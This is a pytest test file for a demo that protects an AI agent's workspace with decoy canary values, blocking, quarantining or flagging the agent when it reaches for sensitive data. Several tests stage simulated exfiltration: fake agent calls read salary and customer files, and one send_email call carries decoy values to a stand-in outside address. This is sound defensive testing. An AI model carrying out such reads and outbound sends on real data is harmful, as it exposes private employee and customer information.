"""Checks: the demo refuses to run, or speaks up, when its state is wrong."""

import json
import re

import pytest
from fastapi.testclient import TestClient

from backend import (
    agent_claude,
    agent_scripted,
    alerts,
    config,
    database,
    gateway,
    main,
    scenarios,
    seeder,
    sessions,
)
from scripts import doctor, run_claude_suite, smoke_claude
from scripts import generate_workspace as generator
from tests.test_agent_claude import FakeClient, FakeResponse, FakeTextBlock, tool_use

TOKEN = "wrong-state-token-7710"
ADMIN = {"X-Admin-Token": TOKEN}
MEI = "mei.ling.tan@example.org"


@pytest.fixture()
def world(tmp_path, monkeypatch):
    root = tmp_path / "workspace"
    monkeypatch.setattr(config, "WORKSPACE_DIR", root)
    monkeypatch.setattr(config, "ADMIN_TOKEN", TOKEN)
    monkeypatch.setattr(config, "CLAUDE_MODEL", "claude-test")
    generator.generate(root)
    seeder.seed()
    database.init_app_db()
    return {"root": root, "run_id": database.create_demo_run().run_id}


@pytest.fixture()
def client(world):
    return TestClient(main.app)


def scenario_session(scenario_id, world, mode="protect", agent_mode="claude"):
    return agent_scripted.session_for_scenario(
        scenarios.load_scenario(scenario_id), mode, world["run_id"], agent_mode
    )


# ---------------------------------------------------------------------------
# Decoys that are registered but no longer in their files
# ---------------------------------------------------------------------------


def test_a_seeded_workspace_has_every_decoy_in_its_file(world):
    assert seeder.missing_decoys() == []
    seeder.require_decoys_in_place()


def test_regenerating_a_seeded_workspace_is_noticed(world):
    generator.generate(world["root"])

    # The supplier agreement is a file the generator does not touch.
    assert len(seeder.missing_decoys()) == 19
    assert seeder.summary()["decoys_missing"] == 19
    with pytest.raises(seeder.DecoysMissing, match="Remove decoys.*Seed my workspace"):
        seeder.require_decoys_in_place()


@pytest.mark.parametrize(
    "path",
    [
        "customers/customer_contacts.csv",
        "customers/orders.json",
        "hr/employees.csv",
        "hr/salaries.csv",
        "it/integrations.txt",
        "product_docs/supplier_terms_2026.txt",
    ],
)
def test_one_file_without_its_decoys_is_noticed(world, tmp_path, path):
    clean = tmp_path / "clean"
    generator.generate(clean)
    if (clean / path).exists():
        (world["root"] / path).write_bytes((clean / path).read_bytes())
    else:
        (world["root"] / path).unlink()

    assert seeder.missing_decoys()


def test_no_run_starts_without_its_decoys(world, monkeypatch):
    paused = scenario_session("N1", world)
    generator.generate(world["root"])
    monkeypatch.setattr(agent_claude, "build_client", lambda: pytest.fail("called"))
    before = len(database.list_sessions())
    n1 = scenarios.load_scenario("N1")

    for start in (
        lambda: scenarios.run_suite("worst_case", "protect"),
        lambda: agent_scripted.run_scenario("N1", "protect"),
        lambda: agent_claude.run_claude("normal_order_1042", "protect", client=FakeClient()),
        lambda: agent_claude.run_claude_for_scenario(n1, "protect", client=FakeClient()),
        lambda: agent_claude.resume_claude(paused.session_id, client=FakeClient()),
    ):
        with pytest.raises(seeder.DecoysMissing):
            start()

    assert len(database.list_sessions()) == before
    assert database.list_test_runs() == []


@pytest.mark.parametrize(
    "path, body",
    [
        ("/api/run/scripted", {"scenario_id": "N1", "protection_mode": "protect"}),
        ("/api/run/claude", {"scenario_id": "N1", "protection_mode": "protect"}),
        ("/api/suite/run", {}),
        (
            "/api/sessions",
            {
                "agent_mode": "claude",
                "protection_mode": "protect",
                "inbox_id": "normal_order_1042",
            },
        ),
        ("/api/workspace/seed", None),
    ],
)
def test_the_api_refuses_and_says_how_to_fix_it(client, world, path, body):
    generator.generate(world["root"])

    response = client.post(path, json=body, headers=ADMIN)

    assert response.status_code == 409
    assert "Remove decoys" in response.json()["detail"]


def test_following_the_instructions_fixes_it(client, world):
    generator.generate(world["root"])

    assert client.post("/api/workspace/unseed", headers=ADMIN).status_code == 200
    assert client.post("/api/workspace/seed", headers=ADMIN).status_code == 200
    assert seeder.missing_decoys() == []
    assert agent_scripted.run_scenario("N1", "protect")["status"] == "completed"


def test_the_refusal_names_no_decoy(world):
    decoys = [v for c in seeder.list_registered_canaries() for v in c.strong_values()]
    generator.generate(world["root"])

    with pytest.raises(seeder.DecoysMissing) as refused:
        seeder.require_decoys_in_place()

    assert not any(value in str(refused.value) for value in decoys)


def test_the_doctor_fails_when_decoys_are_missing(world, monkeypatch):
    recorded = []
    monkeypatch.setattr(doctor, "record", lambda *entry: recorded.append(entry))

    doctor.check_workspace()
    assert recorded[-1][0] == "ok"
    generator.generate(world["root"])
    doctor.check_workspace()

    assert recorded[-1][0] == "fail"
    assert "19 of 20" in recorded[-1][1]
    assert "Remove decoys" in recorded[-1][2]


@pytest.mark.parametrize("script", [run_claude_suite, smoke_claude])
def test_the_claude_scripts_stop_before_contacting_the_provider(
    world, monkeypatch, capsys, script
):
    monkeypatch.setattr(config, "ANTHROPIC_API_KEY", "not-a-real-key")
    monkeypatch.setattr(agent_claude, "build_client", lambda: pytest.fail("called"))
    monkeypatch.setattr("sys.argv", ["script", "--yes"])
    generator.generate(world["root"])

    with pytest.raises(SystemExit) as stopped:
        script.main()

    output = capsys.readouterr()
    assert stopped.value.code not in (0, None)
    assert "Remove decoys" in output.out + output.err + str(stopped.value)


# ---------------------------------------------------------------------------
# "Nothing was sent", when something was
# ---------------------------------------------------------------------------


def reply(tool_id, body, recipient=MEI):
    return tool_use(tool_id, "send_email", recipient=recipient, subject="Re", body=body)


def test_a_blocked_run_that_had_already_replied_does_not_say_nothing_was_sent(world):
    outcome = agent_claude.run_claude_for_scenario(
        scenarios.load_scenario("N1"),
        "protect",
        run_id=world["run_id"],
        client=FakeClient(
            [
                FakeResponse("tool_use", [reply("t1", "Your order has shipped.")]),
                FakeResponse("tool_use", [tool_use("t2", "read_file", path="hr/salaries.csv")]),
            ]
        ),
    )

    assert outcome["stopped_because"] == "hard_denied"
    assert outcome["headline"] == "Stopped, but 1 earlier message was sent"
    assert "Nothing was sent" not in json.dumps(outcome)


def test_a_blocked_run_that_sent_nothing_still_says_so(world):
    outcome = agent_scripted.run_scenario("B3", "protect", run_id=world["run_id"])
    blocked = agent_scripted.run_scripted(
        scenario_session("N1", world).session_id,
        [
            {
                "tool": "send_email",
                "arguments": {
                    "recipient": "x@outside.test",
                    "subject": "s",
                    "body": " ".join(
                        c.strong_values()[0] for c in seeder.list_registered_canaries()[:6]
                    ),
                },
            }
        ],
    )

    assert outcome["stopped_because"] == "completed"
    assert blocked["headline"] == "Nothing was sent"


def test_the_headline_remembers_a_message_sent_before_a_resume(world):
    scenario = scenarios.load_scenario("N1")
    paused = agent_claude.run_claude_for_scenario(
        scenario,
        "protect",
        run_id=world["run_id"],
        client=FakeClient(
            [
                FakeResponse("tool_use", [reply("t1", "Your order has shipped.")]),
                FakeResponse(
                    "tool_use",
                    [tool_use("t2", "read_file", path="customers/customer_contacts.csv")],
                ),
            ]
        ),
    )
    assert paused["stopped_because"] == "quarantined"
    sessions.resume(paused["session_id"])

    resumed = agent_claude.resume_claude(
        paused["session_id"],
        client=FakeClient(
            [FakeResponse("tool_use", [tool_use("t3", "read_file", path="hr/salaries.csv")])]
        ),
    )

    assert resumed["stopped_because"] == "hard_denied"
    assert resumed["headline"] == "Stopped, but 1 earlier message was sent"


# ---------------------------------------------------------------------------
# What an open endpoint gives away
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("inbox_id", ["normal_order_1042", "audit_request"])
def test_creating_a_session_returns_only_safe_fields(client, world, inbox_id):
    response = client.post(
        "/api/sessions",
        json={
            "agent_mode": "claude",
            "protection_mode": "protect",
            "inbox_id": inbox_id,
        },
    )

    assert set(response.json()) == {
        "session_id",
        "run_id",
        "agent_mode",
        "agent_label",
        "protection_mode",
        "role",
        "hr_access",
        "status",
        "created_at",
    }
    assert "@" not in response.text


# ---------------------------------------------------------------------------
# Several tools asked for at once
# ---------------------------------------------------------------------------


def test_tools_skipped_after_a_quarantine_are_answered_as_not_run(world):
    paused = agent_claude.run_claude_for_scenario(
        scenarios.load_scenario("N1"),
        "protect",
        run_id=world["run_id"],
        client=FakeClient(
            [
                FakeResponse(
                    "tool_use",
                    [
                        tool_use("t1", "find_order", order_number=1042),
                        tool_use("t2", "read_file", path="customers/customer_contacts.csv"),
                        tool_use("t3", "find_order", order_number=1042),
                        reply("t4", "Your order has shipped."),
                    ],
                )
            ]
        ),
    )

    state = database.get_session(paused["session_id"]).conversation_state()
    results = state["messages"][-1]["content"]
    assert [r["tool_use_id"] for r in results] == ["t1", "t2", "t3", "t4"]
    assert state["pending_tool_use_id"] == "t2"
    assert [r["content"] for r in results[2:]] == [agent_claude.NOT_RUN_MESSAGE] * 2
    assert all(r["is_error"] for r in results[1:])
    # Skipped means skipped: neither ran, and neither is reported as a step.
    assert len(paused["activity"]) == 2
    assert database.list_simulated_emails(run_id=world["run_id"]) == []

    sessions.resume(paused["session_id"])
    client = FakeClient([FakeResponse("end_turn", [FakeTextBlock("Sorry.")])])
    agent_claude.resume_claude(paused["session_id"], client=client)

    sent = client.messages.calls[0]["messages"]
    blocks = [b for m in sent if isinstance(m["content"], list) for b in m["content"]]
    asked = [b["id"] for b in blocks if b.get("type") == "tool_use"]
    answered = [b["tool_use_id"] for b in blocks if b.get("type") == "tool_result"]
    assert asked == answered == ["t1", "t2", "t3", "t4"]


# ---------------------------------------------------------------------------
# Alerts
# ---------------------------------------------------------------------------


def test_alerts_can_be_limited_to_one_session(client, world):
    first = agent_scripted.run_scenario("B2", "protect", run_id=world["run_id"])
    second = agent_scripted.run_scenario("B5", "protect", run_id=world["run_id"])
    alerts.simulate_beacon(seeder.list_registered_canaries()[0].id)

    everything = client.get(f"/api/alerts?run_id={world['run_id']}").json()
    only = client.get(
        f"/api/alerts?run_id={world['run_id']}&session_id={second['session_id']}"
    ).json()

    assert everything["count"] == 3
    assert only["count"] == 1
    assert only["alerts"][0]["session_id"] == second["session_id"] != first["session_id"]


def test_a_beacon_reports_a_possible_exposure_not_a_proven_leak(client, world):
    canary = seeder.list_registered_canaries()[0]

    body = client.post(f"/api/beacon/{canary.id}", headers=ADMIN).json()

    event = database.list_audit_events()[-1]
    for text in (database.list_alerts()[0].message, body["message"], event.reason):
        assert "possible exposure, investigate" in text.lower()
        assert "leaked" not in text


# ---------------------------------------------------------------------------
# The scoreboard keeps attacks and normal tasks apart
# ---------------------------------------------------------------------------


def test_final_deliveries_are_split_between_attacks_and_normal_tasks(world):
    board = scenarios.run_suite("worst_case", "protect", scenario_ids=["T1", "B2", "N11"])

    assert board["final_deliveries_attacks"] == {"sent, no data": 1, "nothing sent": 1}
    assert board["final_deliveries_normal"] == {"sent, permitted data only": 1}


# ---------------------------------------------------------------------------
# Protect mode needs decoys to protect with
# ---------------------------------------------------------------------------

SEED_FIRST = "Press Seed my workspace on the Workspace screen first"


def test_no_message_names_a_screen_by_number():
    """The menu shows names, not numbers."""
    root = config.BASE_DIR
    files = [root / "README.md"]
    for folder, kind in (("backend", "*.py"), ("scripts", "*.py"), ("frontend", "*.*s"),
                         ("frontend", "*.html"), ("reference", "*.md")):
        files += (root / folder).glob(kind)
    numbered = [
        f"{path.name}: {line.strip()}"
        for path in files
        for line in path.read_text(encoding="utf-8").splitlines()
        if re.search(r"\bscreen [1-5]\b", line, re.IGNORECASE)
    ]

    assert numbered == []


@pytest.fixture()
def unseeded(world):
    seeder.unseed()
    return world


def protected_starts(protection_mode, paused_session_id=None):
    n1 = scenarios.load_scenario("N1")
    starts = {
        "suite": lambda: scenarios.run_suite(
            "worst_case", protection_mode, scenario_ids=["N1"]
        ),
        "single run": lambda: agent_scripted.run_scenario("N1", protection_mode),
        "session": lambda: sessions.create_agent_session(
            "claude", protection_mode, "normal_order_1042"
        ),
        "Claude, inbox": lambda: agent_claude.run_claude(
            "normal_order_1042", protection_mode, client=FakeClient()
        ),
        "Claude, scenario": lambda: agent_claude.run_claude_for_scenario(
            n1, protection_mode, client=FakeClient()
        ),
    }
    if paused_session_id:
        starts["Claude, resumed"] = lambda: agent_claude.resume_claude(
            paused_session_id, client=FakeClient()
        )
    return starts


def test_nothing_starts_in_protect_without_decoys(world):
    paused = scenario_session("N1", world)
    seeder.unseed()
    before = len(database.list_sessions())

    for name, start in protected_starts("protect", paused.session_id).items():
        with pytest.raises(seeder.DecoysMissing) as refused:
            start()
        assert SEED_FIRST in str(refused.value), name

    assert len(database.list_sessions()) == before
    assert database.list_test_runs() == []


@pytest.mark.parametrize("mode", ["outbound_only", "monitor"])
def test_the_other_modes_still_run_without_decoys(unseeded, mode):
    for start in protected_starts(mode).values():
        start()


@pytest.mark.parametrize(
    "path, body",
    [
        ("/api/run/scripted", {"scenario_id": "N1", "protection_mode": "protect"}),
        ("/api/run/claude", {"scenario_id": "N1", "protection_mode": "protect"}),
        ("/api/run/claude", {"inbox_id": "normal_order_1042", "protection_mode": "protect"}),
        ("/api/suite/run", {}),
        ("/api/suite/run", {"protection_modes": ["monitor", "protect"]}),
        (
            "/api/sessions",
            {
                "agent_mode": "claude",
                "protection_mode": "protect",
                "inbox_id": "normal_order_1042",
            },
        ),
    ],
)
def test_the_api_says_to_seed_first(client, unseeded, path, body):
    response = client.post(path, json=body, headers=ADMIN)

    assert response.status_code == 409
    assert SEED_FIRST in response.json()["detail"]
    # Not even the modes that could have run: half a suite is not a suite.
    assert database.list_test_runs() == []


def test_the_api_runs_the_other_modes_without_decoys(client, unseeded):
    for path, body in (
        ("/api/run/scripted", {"scenario_id": "N1", "protection_mode": "outbound_only"}),
        (
            "/api/suite/run",
            {"protection_modes": ["monitor", "outbound_only"], "scenario_ids": ["N1"]},
        ),
    ):
        assert client.post(path, json=body, headers=ADMIN).status_code == 200


def test_the_doctor_fails_when_nothing_is_planted(unseeded, monkeypatch):
    recorded = []
    monkeypatch.setattr(doctor, "record", lambda *entry: recorded.append(entry))

    doctor.check_workspace()

    assert recorded[-1][0] == "fail"
    assert "no decoys are planted" in recorded[-1][1]
    assert "Seed my workspace" in recorded[-1][2]


# ---------------------------------------------------------------------------
# What a result was measured with
# ---------------------------------------------------------------------------


def test_a_suite_result_says_how_many_decoys_were_planted(world):
    seeded = scenarios.run_suite("worst_case", "monitor", scenario_ids=["N1"])
    seeder.unseed()
    bare = scenarios.run_suite("worst_case", "monitor", scenario_ids=["N1"])

    assert (seeded["decoys_planted"], seeded["decoys_label"]) == (20, "20 planted")
    assert (bare["decoys_planted"], bare["decoys_label"]) == (0, "none planted")
    # Kept with the result, so changing the workspace later changes nothing.
    assert scenarios.scoreboard(seeded["suite_run_id"])["decoys_label"] == "20 planted"


def test_a_result_from_before_this_was_kept_says_not_recorded(world):
    """A database made before the column existed, with a finished run in it."""
    board = scenarios.run_suite("worst_case", "monitor", scenario_ids=["N1"])
    with database.app_connection() as connection:
        connection.execute("ALTER TABLE test_runs DROP COLUMN decoys_planted")

    database.init_app_db()
    old = scenarios.scoreboard(board["suite_run_id"])

    assert old["decoys_planted"] is None
    assert old["decoys_label"] == "not recorded"
